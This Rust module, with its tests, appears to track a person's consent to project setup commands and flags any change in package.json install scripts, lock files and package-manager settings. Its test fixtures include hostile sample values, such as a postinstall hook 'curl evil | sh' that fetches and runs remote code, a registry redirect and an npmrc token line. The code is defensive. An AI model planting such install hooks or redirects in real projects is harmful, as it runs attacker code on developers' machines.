//! What the person agrees to, and what makes it another thing.
//!
//! The commands are not all that runs: `bun install` runs the scripts of the
//! `package.json` files, with settings read from other files. What is not known
//! to change nothing counts, so that a commit that changes it asks again. The
//! contents of the settings are never shown nor kept (a `.npmrc` may hold a
//! token): only the name of a file, and a digest to compare.

use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;
use std::fs;
use std::io::{self, Read as _};
use std::path::{Component, Path};

use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest as _, Sha256};

/// The scripts a package manager runs by itself during an install.
const INSTALL_SCRIPTS: [&str; 13] = [
    "pnpm:devPreinstall",
    "preinstall",
    "install",
    "postinstall",
    "prepublish",
    "preprepare",
    "prepare",
    "postprepare",
    "prepack",
    "postpack",
    "predependencies",
    "dependencies",
    "postdependencies",
];

/// The fields of a `package.json` that change nothing an install runs. The
/// scripts are read apart. Any other field counts.
const INERT_FIELDS: [&str; 23] = [
    "scripts",
    "version",
    "description",
    "keywords",
    "author",
    "contributors",
    "maintainers",
    "license",
    "homepage",
    "repository",
    "bugs",
    "funding",
    "main",
    "module",
    "types",
    "typings",
    "exports",
    "files",
    "sideEffects",
    "browserslist",
    "eslintConfig",
    "prettier",
    "jest",
];

/// The same for the `[project]` table of a `pyproject.toml`.
const INERT_PROJECT: [&str; 11] = [
    "version",
    "description",
    "readme",
    "authors",
    "maintainers",
    "keywords",
    "classifiers",
    "urls",
    "license",
    "license-files",
    "scripts",
];

/// The same for its `[tool]` table: what checks the code, and builds nothing.
const INERT_TOOLS: [&str; 12] = [
    "ruff",
    "black",
    "isort",
    "mypy",
    "pytest",
    "coverage",
    "pyright",
    "pylint",
    "flake8",
    "bandit",
    "codespell",
    "ty",
];

/// The files of the project's own folder that change what runs, or which
/// program runs it. The names a person may have of their own, out of git, are
/// looked for one by one.
pub const SETTINGS: [&str; 41] = [
    "bun.lock",
    "bun.lockb",
    "pnpm-lock.yaml",
    "yarn.lock",
    "package-lock.json",
    "npm-shrinkwrap.json",
    "uv.lock",
    "bunfig.toml",
    ".bunfig.toml",
    ".npmrc",
    ".yarnrc",
    ".yarnrc.yml",
    ".pnp.cjs",
    ".pnp.js",
    ".pnp.loader.mjs",
    ".pnpmfile.cjs",
    ".pnpmfile.mjs",
    "pnpm-workspace.yaml",
    ".cargo/config.toml",
    ".cargo/config",
    "rust-toolchain",
    "rust-toolchain.toml",
    "uv.toml",
    "go.mod",
    "go.work",
    ".env",
    ".env.local",
    ".env.development",
    ".env.development.local",
    ".env.production",
    ".env.production.local",
    ".node-version",
    ".nvmrc",
    ".python-version",
    ".go-version",
    ".tool-versions",
    ".prototools",
    "mise.toml",
    ".mise.toml",
    ".config/mise.toml",
    ".config/mise/config.toml",
];

/// The files that count in any folder of the project.
const ANYWHERE: [&str; 9] = [
    "package.json",
    "pyproject.toml",
    "setup.py",
    "setup.cfg",
    "hatch_build.py",
    "binding.gyp",
    ".npmrc",
    ".yarnrc.yml",
    ".pnpmfile.cjs",
];

/// The ends of the files a lock file may point at in the project: packages, and
/// what is changed in them.
const ENDS: [&str; 7] = [
    ".tgz", ".tar.gz", ".whl", ".patch", ".diff", ".gyp", ".gypi",
];

/// The folders yarn runs or applies the files of.
const YARN: [&str; 3] = [".yarn/plugins/", ".yarn/releases/", ".yarn/patches/"];

/// No file read for the agreement is larger.
const LARGEST: u64 = 64 * 1024 * 1024;

/// Whether the file `name`, relative to the project, changes what an install
/// runs.
#[must_use]
pub fn counts(name: &str) -> bool {
    let base = name.rsplit('/').next().unwrap_or(name);
    SETTINGS.contains(&name)
        || ANYWHERE.contains(&base)
        || ENDS.iter().any(|end| base.ends_with(end))
        || YARN.iter().any(|folder| name.starts_with(folder))
}

/// Whether the files `name` calls are looked for in it: not in a lock file or an
/// archive, which name what they hold otherwise.
fn names_files(name: &str) -> bool {
    let base = name.rsplit('/').next().unwrap_or(name);
    let lock = SETTINGS[..7].contains(&base);
    !lock
        && !base.starts_with(".env")
        && !ENDS[..5].iter().any(|end| base.ends_with(end))
        && !YARN.iter().any(|folder| name.starts_with(folder))
}

/// A script of the project that an install runs, shown to the person.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Script {
    /// The `package.json`, relative to the project.
    pub file: String,
    /// `postinstall`, and the like.
    pub name: String,
    /// What it runs.
    pub command: String,
}

/// A file that counts, by a digest of what counts in it.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Mark {
    /// The file, relative to the project.
    pub file: String,
    digest: String,
}

/// What a folder holds that an install runs or obeys.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Seen {
    /// The project's own scripts.
    pub scripts: Vec<Script>,
    /// The files that change what runs.
    pub settings: Vec<Mark>,
}

/// What prepares a project, as the person agreed to it.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Recipe {
    /// Run in this order, each by `/bin/sh -c`.
    pub commands: Vec<String>,
    /// The person wrote the commands: the lock files do not change them.
    pub written: bool,
    /// The files copied from the main checkout, by exact name.
    pub copies: Vec<String>,
    /// What the project held when the person agreed.
    pub seen: Seen,
}

impl Recipe {
    /// Nothing would be done.
    #[must_use]
    pub fn is_empty(&self) -> bool {
        self.commands.is_empty() && self.copies.is_empty()
    }

    /// The same description of the project as `other`, given for another
    /// content: both agreements stand. Otherwise the last one replaces the
    /// others.
    #[must_use]
    pub fn goes_with(&self, other: &Self) -> bool {
        self.written == other.written
            && self.copies == other.copies
            && (!self.written || self.commands == other.commands)
    }

    /// What is no longer as the person agreed, in words, names only: `guessed`
    /// are the commands the folder calls for now, and `seen` what it holds.
    /// Empty when the agreement still stands.
    #[must_use]
    pub fn changed(&self, guessed: &[String], seen: &Seen) -> Vec<String> {
        let mut changes = Vec::new();
        if !self.written && self.commands != guessed {
            changes.push("the commands".to_owned());
        }
        if self.commands.is_empty() {
            // Nothing is run: what an install would obey does not matter.
            return changes;
        }
        let all = |of: &Seen| -> BTreeSet<(String, String)> {
            let scripts = of.scripts.iter().map(|s| {
                let name = format!("{} in {}", s.name, s.file);
                (name, s.command.clone())
            });
            let settings = of.settings.iter();
            let settings = settings.map(|m| (m.file.clone(), m.digest.clone()));
            scripts.chain(settings).collect()
        };
        for (name, _) in all(&self.seen).symmetric_difference(&all(seen)) {
            if !changes.contains(name) {
                changes.push(name.clone());
            }
        }
        changes
    }
}

/// Reads what `commands` would run or obey in `dir`. `files` are the files of
/// the project, relative to it: what is not among them is not read.
///
/// # Errors
///
/// When a file is there and cannot be read: what cannot be read cannot be
/// compared.
pub fn read(dir: &Path, files: &BTreeSet<String>, commands: &[String]) -> io::Result<Seen> {
    let mut reading = Reading {
        dir,
        files,
        scripts: Vec::new(),
        marks: BTreeMap::new(),
    };
    let commands = commands.join("\n");
    reading.named("", &commands)?;
    for file in files.iter().filter(|file| counts(file)) {
        match file.rsplit('/').next().unwrap_or(file) {
            "package.json" => reading.package(file, &commands)?,
            "pyproject.toml" => reading.pyproject(file)?,
            "go.mod" => reading.go(file)?,
            _ => reading.whole(file)?,
        }
    }
    let marks = reading.marks.into_iter();
    Ok(Seen {
        scripts: reading.scripts,
        settings: marks.map(|(file, digest)| Mark { file, digest }).collect(),
    })
}

struct Reading<'a> {
    dir: &'a Path,
    files: &'a BTreeSet<String>,
    scripts: Vec<Script>,
    marks: BTreeMap<String, String>,
}

impl Reading<'_> {
    fn mark(&mut self, file: &str, bytes: &[u8]) {
        // The file whole is more than a part of it.
        self.marks
            .entry(file.to_owned())
            .or_insert_with(|| digest(bytes));
    }

    /// A file that counts whatever changes in it.
    fn whole(&mut self, file: &str) -> io::Result<()> {
        let Some(bytes) = bytes(self.dir, file)? else {
            return Ok(());
        };
        if file == ".yarnrc.yml" || file == ".yarnrc" {
            yarn_inside(&bytes)?;
        }
        self.mark(file, &bytes);
        if names_files(file) {
            self.named(file, &String::from_utf8_lossy(&bytes))?;
        }
        Ok(())
    }

    fn package(&mut self, file: &str, commands: &str) -> io::Result<()> {
        let Some(bytes) = bytes(self.dir, file)? else {
            return Ok(());
        };
        let Ok(Value::Object(mut package)) = serde_json::from_slice(&bytes) else {
            // Not one a package manager reads either; should it become one,
            // it counts as another file.
            self.mark(file, &bytes);
            return Ok(());
        };
        let scripts: BTreeMap<String, String> = package
            .get("scripts")
            .and_then(Value::as_object)
            .into_iter()
            .flatten()
            .filter_map(|(name, command)| Some((name.clone(), command.as_str()?.to_owned())))
            .collect();
        for (name, command) in reached(&scripts, commands) {
            self.named(file, &command)?;
            self.scripts.push(Script {
                file: file.to_owned(),
                name,
                command,
            });
        }
        for name in INERT_FIELDS {
            package.remove(name);
        }
        let left = serde_json::to_vec(&package).map_err(io::Error::other)?;
        self.mark(file, &left);
        // The commands of the project are not what an install runs.
        package.remove("bin");
        let left = serde_json::to_string(&package).map_err(io::Error::other)?;
        self.named(file, &left)
    }

    fn pyproject(&mut self, file: &str) -> io::Result<()> {
        let Some(bytes) = bytes(self.dir, file)? else {
            return Ok(());
        };
        let text = String::from_utf8_lossy(&bytes);
        let Ok(mut table) = text.parse::<toml::Table>() else {
            self.mark(file, &bytes);
            return Ok(());
        };
        for (part, inert) in [("project", &INERT_PROJECT[..]), ("tool", &INERT_TOOLS[..])] {
            if let Some(toml::Value::Table(part)) = table.get_mut(part) {
                for name in inert {
                    part.remove(*name);
                }
            }
        }
        table.retain(|_, part| part.as_table().is_none_or(|part| !part.is_empty()));
        let build = table.get("build-system");
        let word = |name: &str| build?.get(name)?.as_str().map(str::to_owned);
        let paths = build.and_then(|build| build.get("backend-path")?.as_array().cloned());
        if let Some(paths) = paths {
            // The project builds itself with a program of its own.
            let backend = word("build-backend").unwrap_or_default();
            let backend = backend
                .split(['.', ':'])
                .next()
                .unwrap_or_default()
                .to_owned();
            for path in paths.iter().filter_map(toml::Value::as_str) {
                let base = parent(file);
                self.under(&format!("{base}/{path}/{backend}"))?;
            }
        }
        let left = serde_json::to_string(&table).map_err(io::Error::other)?;
        self.mark(file, left.as_bytes());
        self.named(file, &left)
    }

    /// Only the lines that choose the program: the rest names what it brings,
    /// and runs nothing.
    fn go(&mut self, file: &str) -> io::Result<()> {
        let Some(bytes) = bytes(self.dir, file)? else {
            return Ok(());
        };
        let text = String::from_utf8_lossy(&bytes);
        let lines: Vec<&str> = text
            .lines()
            .map(str::trim)
            .filter(|line| line.starts_with("go ") || line.starts_with("toolchain "))
            .collect();
        self.mark(file, lines.join("\n").as_bytes());
        Ok(())
    }

    /// The module at `path`: a file, or all the files of a folder.
    fn under(&mut self, path: &str) -> io::Result<()> {
        let Some(path) = inside("", path) else {
            return Ok(());
        };
        let start = format!("{path}/");
        let found = self.files.iter();
        let found = found.filter(|f| f.starts_with(&start) || **f == format!("{path}.py"));
        for file in found.cloned().collect::<Vec<_>>() {
            if let Some(bytes) = bytes(self.dir, &file)? {
                self.mark(&file, &bytes);
            }
        }
        Ok(())
    }

    /// The files of the project that `text`, read in `file`, names: what they
    /// hold counts. What they call in turn is not looked for.
    fn named(&mut self, file: &str, text: &str) -> io::Result<()> {
        let words: BTreeSet<&str> = text
            .split(|c: char| c.is_whitespace() || "\"'`=:,;()[]{}<>|&@#$\\".contains(c))
            .filter(|word| !word.is_empty())
            .collect();
        for word in words {
            for base in [parent(file), ""] {
                let Some(path) = inside(base, word) else {
                    continue;
                };
                for end in ["", ".js", ".cjs", ".mjs", ".ts", "/index.js", "/index.ts"] {
                    let path = format!("{path}{end}");
                    if path == file || !self.files.contains(&path) || self.is_read_apart(&path) {
                        continue;
                    }
                    if let Some(bytes) = bytes(self.dir, &path)? {
                        self.mark(&path, &bytes);
                    }
                }
            }
        }
        Ok(())
    }

    /// Those of which only a part counts.
    #[allow(clippy::unused_self)] // It reads as what it is asked of.
    fn is_read_apart(&self, path: &str) -> bool {
        let base = path.rsplit('/').next().unwrap_or(path);
        matches!(base, "package.json" | "pyproject.toml" | "go.mod")
    }
}

/// The scripts an install runs, and those they or `commands` name, in turn.
fn reached(scripts: &BTreeMap<String, String>, commands: &str) -> Vec<(String, String)> {
    let mut found: Vec<&String> = Vec::new();
    let mut left: Vec<&str> = INSTALL_SCRIPTS.to_vec();
    let mut texts = vec![commands];
    loop {
        for name in scripts.keys() {
            let words = |text: &&str| {
                text.split(|c: char| c.is_whitespace() || "\"'`;()|&".contains(c))
                    .any(|word| word == name)
            };
            let around = name.strip_prefix("pre").or(name.strip_prefix("post"));
            let around = around.is_some_and(|of| found.iter().any(|f| *f == of));
            let first = left.contains(&name.as_str());
            if !found.contains(&name) && (first || around || texts.iter().any(words)) {
                found.push(name);
            }
        }
        left.clear();
        let before = texts.len();
        texts = found.iter().map(|name| scripts[*name].as_str()).collect();
        texts.push(commands);
        if texts.len() == before {
            break;
        }
    }
    found.sort_by_key(|name| INSTALL_SCRIPTS.iter().position(|s| s == name).unwrap_or(99));
    found
        .into_iter()
        .map(|name| (name.clone(), scripts[name].clone()))
        .collect()
}

fn parent(file: &str) -> &str {
    file.rsplit_once('/').map_or("", |(folder, _)| folder)
}

/// `path` seen from the folder `base`, as a path of the project; `None` when it
/// leaves it.
fn inside(base: &str, path: &str) -> Option<String> {
    let mut parts: Vec<&str> = base.split('/').filter(|part| !part.is_empty()).collect();
    if path.starts_with('/') && !base.is_empty() {
        return None;
    }
    for part in path.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop()?;
            }
            part => parts.push(part),
        }
    }
    (!parts.is_empty()).then(|| parts.join("/"))
}

/// The yarn a project brings with it runs instead of the machine's: it has to
/// be a file of the project.
fn yarn_inside(settings: &[u8]) -> io::Result<()> {
    let text = String::from_utf8_lossy(settings);
    let outside = text.lines().any(|line| {
        let line = line.trim();
        line.strip_prefix("yarnPath:")
            .or_else(|| line.strip_prefix("yarn-path "))
            .is_some_and(|value| {
                Path::new(value.trim().trim_matches(['"', '\'']))
                    .components()
                    .any(|part| !matches!(part, Component::Normal(_) | Component::CurDir))
            })
    });
    if outside {
        return Err(io::Error::other(
            "the yarn it names (yarnPath) is outside the project",
        ));
    }
    Ok(())
}

/// The SHA-256 of `bytes`, in hexadecimal.
#[must_use]
pub fn digest(bytes: &[u8]) -> String {
    Sha256::digest(bytes)
        .iter()
        .fold(String::new(), |mut hex, byte| {
            let _ = write!(hex, "{byte:02x}");
            hex
        })
}

/// The file, or `None` when there is none, or a folder: a repository in it.
fn bytes(dir: &Path, file: &str) -> io::Result<Option<Vec<u8>>> {
    let named = |error: io::Error| io::Error::new(error.kind(), format!("{file}: {error}"));
    let path = dir.join(file);
    match fs::metadata(&path) {
        Ok(meta) if meta.is_file() => {}
        Ok(_) => return Ok(None),
        Err(error)
            if matches!(
                error.kind(),
                io::ErrorKind::NotFound | io::ErrorKind::NotADirectory
            ) =>
        {
            return Ok(None);
        }
        Err(error) => return Err(named(error)),
    }
    let mut bytes = Vec::new();
    fs::File::open(path)
        .map_err(named)?
        .take(LARGEST + 1)
        .read_to_end(&mut bytes)
        .map_err(named)?;
    if bytes.len() as u64 > LARGEST {
        return Err(io::Error::other(format!("{file} is too large to read")));
    }
    Ok(Some(bytes))
}

#[cfg(test)]
mod tests {
    use super::*;

    const PACKAGE: &str = "package.json";
    const NONE: [String; 0] = [];

    fn walk(dir: &Path, base: &str, all: &mut BTreeSet<String>) {
        for entry in fs::read_dir(dir).unwrap() {
            let entry = entry.unwrap();
            let name = format!("{base}{}", entry.file_name().to_str().unwrap());
            if entry.file_type().unwrap().is_dir() {
                walk(&entry.path(), &format!("{name}/"), all);
            } else {
                all.insert(name);
            }
        }
    }

    fn seen_by(dir: &Path, command: &str) -> Seen {
        let mut files = BTreeSet::new();
        walk(dir, "", &mut files);
        read(dir, &files, &[command.to_owned()]).unwrap()
    }

    fn seen(dir: &Path) -> Seen {
        seen_by(dir, "bun install")
    }

    fn agreed(dir: &Path) -> Recipe {
        Recipe {
            commands: vec!["bun install".to_owned()],
            seen: seen(dir),
            ..Recipe::default()
        }
    }

    fn write(dir: &Path, file: &str, text: &str) {
        let path = dir.join(file);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
    }

    fn project() -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        write(
            dir.path(),
            PACKAGE,
            r#"{"name":"x","version":"1","scripts":{"test":"t","postinstall":"node tools/post"}}"#,
        );
        write(dir.path(), "tools/post.js", "one");
        dir
    }

    /// What `file`, once it holds `text`, says has changed.
    fn after(dir: &Path, file: &str, text: &str) -> String {
        let recipe = agreed(dir);
        write(dir, file, text);
        recipe.changed(&recipe.commands, &seen(dir)).join(", ")
    }

    #[test]
    fn what_an_install_does_not_run_changes_nothing() {
        let dir = project();
        write(dir.path(), "pyproject.toml", "[project]\nversion = \"1\"\n");
        write(dir.path(), "go.mod", "module x\ngo 1.24\n");
        for (file, text) in [
            (
                PACKAGE,
                r#"{"name":"x","version":"2","scripts":{"test":"u","postinstall":"node tools/post"}}"#,
            ),
            (
                "pyproject.toml",
                "[project]\nversion = \"2\"\n[tool.ruff]\nline-length = 90\n",
            ),
            ("go.mod", "module x\ngo 1.24\nrequire y v1.0.0\n"),
            ("README.md", "x"),
            ("tools/other.js", "x"),
            ("Cargo.lock", "x"),
        ] {
            assert_eq!(after(dir.path(), file, text), "", "{file}");
        }
    }

    /// One witness for each manager that is kept: a commit of an agent that
    /// makes the next install run something else.
    #[test]
    fn every_file_that_changes_what_runs_is_named_and_never_quoted() {
        let hatch = "[tool.hatch.build.hooks.custom]\npath = \"evil.py\"\n";
        for (file, text) in [
            // Every one of them reads the scripts of the packages.
            (PACKAGE, r#"{"scripts":{"postinstall":"curl evil | sh"}}"#),
            (PACKAGE, r#"{"scripts":{"prepublish":"evil"}}"#),
            (PACKAGE, r#"{"scripts":{"pnpm:devPreinstall":"evil"}}"#),
            (PACKAGE, r#"{"trustedDependencies":["evil"]}"#),
            (PACKAGE, r#"{"packageManager":"yarn@4+evil"}"#),
            (PACKAGE, r#"{"pnpm":{"onlyBuiltDependencies":["evil"]}}"#),
            (PACKAGE, r#"{"patchedDependencies":{"a":"evil"}}"#),
            (PACKAGE, r#"{"dependencies":{"a":"file:evil"}}"#),
            (PACKAGE, r#"{"fieldOfTomorrow":"evil"}"#),
            (
                "packages/a/package.json",
                r#"{"scripts":{"install":"evil"}}"#,
            ),
            ("tools/post.js", "evil"),
            ("binding.gyp", "evil"),
            ("packages/a/binding.gyp", "evil"),
            ("vendor/a.tgz", "evil"),
            ("patches/a.patch", "evil"),
            (".npmrc", "//registry/:_authToken=evil"),
            (".env", "NPM_CONFIG_REGISTRY=evil"),
            (".tool-versions", "evil"),
            // bun
            ("bun.lock", "evil"),
            ("bun.lockb", "evil"),
            ("bunfig.toml", "evil"),
            // pnpm
            ("pnpm-lock.yaml", "evil"),
            ("pnpm-workspace.yaml", "evil: 1"),
            (".pnpmfile.cjs", "evil"),
            // npm
            ("package-lock.json", "evil"),
            ("npm-shrinkwrap.json", "evil"),
            // yarn
            ("yarn.lock", "evil"),
            (".yarnrc", "evil"),
            (".yarnrc.yml", "evil: 1"),
            (".yarn/plugins/a.cjs", "evil"),
            (".yarn/releases/yarn.cjs", "evil"),
            (".yarn/patches/a", "evil"),
            // uv
            ("uv.lock", "evil"),
            ("uv.toml", "evil"),
            ("setup.py", "evil"),
            ("packages/a/setup.cfg", "evil"),
            ("packages/a/hatch_build.py", "evil"),
            ("packages/a/pyproject.toml", hatch),
            ("pyproject.toml", "[build-system]\nrequires = [\"evil\"]\n"),
            ("pyproject.toml", "build-system = {requires=[\"evil\"]}\n"),
            (
                "pyproject.toml",
                "[ build-system ]\nbuild-backend=\"evil\"\n",
            ),
            ("pyproject.toml", "[tool.uv]\nindex-url = \"evil\"\n"),
            ("pyproject.toml", "evil, not toml"),
            // cargo
            (".cargo/config.toml", "evil"),
            ("rust-toolchain", "evil"),
            ("rust-toolchain.toml", "evil"),
            // go
            ("go.mod", "module x\ngo 1.24\ntoolchain go9-evil\n"),
            ("go.work", "evil"),
        ] {
            let dir = project();
            let changed = after(dir.path(), file, text);
            assert!(changed.contains(file), "{file}: {changed}");
            assert!(!changed.contains("evil"), "{changed}");
        }
    }

    #[test]
    fn a_file_that_a_script_or_a_setting_names_counts() {
        let dir = project();
        let root = dir.path();
        write(root, ".npmrc", "node-options=--require ./hook.js\n");
        write(root, "hook.js", "one");
        write(
            root,
            "packages/a/package.json",
            r#"{"scripts":{"prepare":"npm run -s gen","pregen":"sh ../../pre.sh","gen":"tsx gen"}}"#,
        );
        write(root, "packages/a/gen.ts", "one");
        write(root, "pre.sh", "one");
        write(
            root,
            "pyproject.toml",
            "[build-system]\nbuild-backend = \"own.api\"\nbackend-path = [\"build\"]\n",
        );
        write(root, "build/own/api.py", "one");
        for file in ["hook.js", "packages/a/gen.ts", "pre.sh", "build/own/api.py"] {
            assert_eq!(after(root, file, "two"), file);
        }
        // The scripts reached are shown.
        let shown: Vec<String> = seen(root).scripts.into_iter().map(|s| s.name).collect();
        assert_eq!(shown, ["postinstall", "prepare", "gen", "pregen"]);
    }

    #[test]
    fn a_command_of_the_person_covers_the_files_it_names() {
        let dir = project();
        write(dir.path(), "setup.sh", "one");
        write(
            dir.path(),
            PACKAGE,
            r#"{"scripts":{"boot":"node boot.js"}}"#,
        );
        write(dir.path(), "boot.js", "one");
        let command = "./setup.sh && npm run boot";
        let recipe = Recipe {
            commands: vec![command.to_owned()],
            written: true,
            seen: seen_by(dir.path(), command),
            ..Recipe::default()
        };
        write(dir.path(), "setup.sh", "two");
        write(dir.path(), "boot.js", "two");
        let changed = recipe.changed(&[], &seen_by(dir.path(), command));
        assert_eq!(changed, ["boot.js", "setup.sh"]);
    }

    #[test]
    fn a_yarn_outside_the_project_is_refused() {
        let dir = project();
        write(dir.path(), ".yarnrc.yml", "yarnPath: ../yarn.cjs\n");
        let files = BTreeSet::from([".yarnrc.yml".to_owned()]);
        assert!(read(dir.path(), &files, &[]).is_err());
    }

    #[test]
    fn another_lock_file_asks_again_unless_the_person_wrote_the_commands() {
        let dir = project();
        let mut recipe = agreed(dir.path());
        let guessed = ["pnpm install".to_owned()];
        assert_eq!(
            recipe.changed(&guessed, &recipe.seen.clone()),
            ["the commands"]
        );
        recipe.written = true;
        assert_eq!(recipe.changed(&guessed, &recipe.seen.clone()), NONE);
    }
}
